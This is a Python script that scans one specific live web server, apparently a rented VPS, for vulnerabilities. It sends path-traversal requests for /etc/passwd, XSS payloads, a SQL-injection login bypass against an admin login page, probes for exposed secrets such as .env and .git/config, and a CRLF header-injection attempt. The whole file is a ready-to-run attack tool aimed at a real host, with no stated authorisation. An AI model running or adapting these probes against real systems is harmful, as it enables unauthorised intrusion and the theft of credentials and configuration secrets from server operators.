#!/usr/bin/env python3
import http.client
import itertools

HOST = "ik1-217-78620.vs.sakura.ne.jp"
PORT = 8080
_counter = itertools.count()


def req(method, path, body=None, headers=None):
    headers = dict(headers or {})
    headers.setdefault("User-Agent", f"vuln-scan-{next(_counter)}")
    conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
    try:
        conn.request(method, path, body=body, headers=headers)
        resp = conn.getresponse()
        data = resp.read()
        return resp.status, {k: v for k, v in resp.getheaders()}, data
    finally:
        conn.close()


def check(name, method, path, body=None, headers=None):
    try:
        status, hdrs, data = req(method, path, body, headers)
        print(f"[{name}] {method} {path} -> {status} ({len(data)} bytes)")
        return status, hdrs, data
    except Exception as e:
        print(f"[{name}] {method} {path} -> ERROR {e}")
        return None, None, None


print("== security headers ==")
status, hdrs, data = check("root", "GET", "/")
for h in ["Server", "X-Frame-Options", "Content-Security-Policy",
          "X-Content-Type-Options", "Strict-Transport-Security", "Referrer-Policy"]:
    print(f"    {h}: {hdrs.get(h, '(missing)')}")

print("== path traversal ==")
for p in ["/../../etc/passwd", "/..%2f..%2fetc%2fpasswd",
          "/%2e%2e/%2e%2e/etc/passwd", "/admin/../../etc/passwd",
          "/%252e%252e/%252e%252e/etc/passwd"]:
    check("traversal", "GET", p)

print("== http methods ==")
for m in ["OPTIONS", "PUT", "DELETE", "TRACE", "PATCH"]:
    check("method", m, "/")

print("== xss ==")
check("xss", "GET", "/admin/auth?sid=%3Cscript%3Ealert(1)%3C/script%3E&stage=1")
check("xss2", "GET", "/admin/auth?sid=%22%3E%3Cimg%20src=x%20onerror=alert(1)%3E&stage=1")

print("== sqli (fake login) ==")
check("sqli", "POST", "/admin/login.php",
      body="username=admin'%20OR%20'1'='1&password=x",
      headers={"Content-Type": "application/x-www-form-urlencoded"})

print("== directory enum ==")
for p in ["/robots.txt", "/.env", "/.git/config", "/.git/HEAD", "/config.php",
          "/backup.sql", "/admin/panel", "/admin/auth", "/stats",
          "/.htaccess", "/server-status", "/wp-admin/", "/phpinfo.php"]:
    check("enum", "GET", p)

print("== header injection ==")
check("hdr", "GET", "/", headers={"X-Forwarded-For": "127.0.0.1\r\nX-Injected: 1"})
